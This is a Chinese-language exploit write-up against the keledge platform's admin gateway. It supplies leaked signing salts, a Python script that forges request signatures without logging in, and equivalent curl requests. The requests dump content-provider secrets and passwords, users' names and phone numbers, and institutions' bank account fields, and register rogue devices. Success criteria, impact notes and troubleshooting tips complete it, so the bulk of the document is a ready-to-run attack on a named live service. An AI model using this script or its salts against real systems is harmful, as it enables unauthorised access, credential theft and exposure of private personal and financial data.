# 可知平台（keledge）后台网关 kezhi_admin 签名伪造 + 后台接口批量拖数（aqr/list 288 家 DCD 凭据 / user-white/list PII / device/bind 注册设备）

## 前置条件
- 无任何账号 / 登录态，AccessToken / DeviceToken 留空。
- 签名盐与算法来自 admin.keledge.com 前端 JS（setToken 硬编码，匿名可下）：
  - 盐：`23LKIUHyjn&*(tfs`
  - 算法：`Token = sha1(按 key 小写排序后 'k=v' 无分隔符直拼 + 盐)`
  - AppId 固定 `6`，BridgePlatformName=`kezhi_admin`
- 网关基址：`https://gateway.keledge.com/transfer/v1/api`

## 复现脚本（Python）
```python
import hashlib, uuid, urllib.request, urllib.parse

SALT = '23LKIUHyjn&*(tfs'          # kezhi_admin 后台签名盐（admin.keledge.com setToken 泄露）
APPID = '6'
BASE = 'https://gateway.keledge.com/transfer/v1/api'

def forge(params: dict) -> str:
    keys = sorted([k for k in params if k != 'Token'], key=lambda k: k.lower())
    s = ''.join(f'{k}={params[k]}' for k in keys) + SALT
    return hashlib.sha1(s.encode('utf-8')).hexdigest()

def call(path, extra=None, method='GET'):
    params = {
        'AccessToken': '', 'DeviceToken': '',
        'ApiName': path, 'BridgePlatformName': 'kezhi_admin',
        'AppId': APPID, 'apiversion': '1.0', 'appversion': '1.3.3',
        'ps': '100', 'random': '0.1',
        'nonce': str(uuid.uuid4()), 'timestamp': '2026-11-11 17:00:00',
    }
    if extra:
        params.update(extra)
    params['Token'] = forge(params)
    url = BASE + path + '?' + urllib.parse.urlencode(params)
    req = urllib.request.Request(url, method=method)
    with urllib.request.urlopen(req) as r:
        return r.read().decode('utf-8')

if __name__ == '__main__':
    print(call('/aqr/list'))                 # 288 家内容提供方 DCD 凭据
    print(call('/user-white/list'))          # 用户白名单 PII（真实姓名/手机号/机构）
    print(call('/device/bind', {'title': 'kezhi_admin', 'devicetoken': str(uuid.uuid4())}, 'POST'))
    # print(call('/promotion-record/list'))  # 1595 条推广记录（真实手机号）
    # print(call('/promotion-code/list'))    # 1631 条推广码（Remark 含姓名）
    # print(call('/organization/list'))      # 全量机构列表
```

## 等效 curl
```
# aqr/list（Token 用脚本算出后替换）
GET https://gateway.keledge.com/transfer/v1/api/aqr/list?AccessToken=&DeviceToken=&ApiName=/v1/api/aqr/list&BridgePlatformName=kezhi_admin&AppId=6&apiversion=1.0&appversion=1.3.3&cp=1&ps=100&random=0.5&nonce=<32hex>&timestamp=2026-11-11+17:00:00&Token=<sha1>

# user-white/list（泄露 PII）
GET https://gateway.keledge.com/transfer/v1/api/user-white/list?random=0.5&BridgePlatformName=kezhi_admin&ApiName=/v1/api/user-white/list&AppId=6&apiversion=1.0&appversion=1.3.3&nonce=<32hex>&timestamp=<utc>&Token=<sha1>

# device/bind（POST，非预期注册设备）
POST https://gateway.keledge.com/transfer/v1/api/device/bind   (form: title=kezhi_admin&devicetoken=<uuid>&...+Token=<sha1>)
```

## 判据（有回显才算命中）
- `HTTP 200`，body 含 `"Success":true` + `"Code":200`。
- `/aqr/list`：`Data.RecordCount`=288，`ItemList[]` 每条含 `AqrId`/`Title`/`Secret`/`Password`/`SerialNumber`/`ContentProviderId`/`VerifyUrl`/`RSAPublicKey`，例：
  `{"AqrId":"P00003-01","Title":"人民邮电出版社有限公司","VerifyUrl":"https://renyou.keledge.com","VerifyPort":50002,"Secret":"<REDACTED>","Password":"<REDACTED>","SerialNumber":"<REDACTED>","RSAPublicKey":"-----BEGIN PUBLIC KEY-----..."}`
- `/user-white/list`：`Data.ItemList[]` 含 `RealName`、`MobileNumber`、`UserOrg.Title`，例：`{"RealName":"新用户-xxx","MobileNumber":"<REDACTED>","UserOrg":{"Title":"内蒙古大学"}}`
- `/device/bind`：返回 `{"Success":true,"Data":{"DeviceToken":"<uuid>","DeviceKey":"<REDACTED>"}}`
- `/promotion-record/list`：`RecordCount`=1595，ItemList 含真实手机号 MobileNumber/NickName/OrganizationTitle/PromotionCode。
- `/promotion-code/list`：`RecordCount`=1631，`Remark` 字段含姓名。
- `/organization/list`：全量机构（Title/Province/CreateTime/Account/CardNo/BankOfDeposit）。

## 价值与影响
- aqr/list 的 Secret/Password/RSAPublicKey 即数字内容发行平台 dcdgateway.keledge.com 的内容网关密钥，可冒充内容提供方对接 DCD 平台。
- user-white/list 泄露真实姓名+手机号+机构 PII；organization/list 泄露机构银行账户信息（Account/CardNo/BankOfDeposit）。
- device/bind 可伪造注册设备拿 DeviceKey，配合其它网关接口进一步利用。

## 失败常见原因
1. 盐/AppId 用错：kezhi_admin 后台用 `23LKIUHyjn&*(tfs` + AppId=6；kezhi_web 前台用 `OI2W_YeeUw%OHutldsad1xae1` + AppId=7，两者不可混。
2. 拼接错误：key 必须按小写排序、k=v 之间不能加 `&` 或额外分隔符；Token 本身不参与签名。
3. 返回 `Code:11`（签名错误）：多为排序/拼接/timestamp 格式问题；timestamp 需含空格，nonce 每次随机。
4. ps 过大被限流：降到 100 以下逐页重试。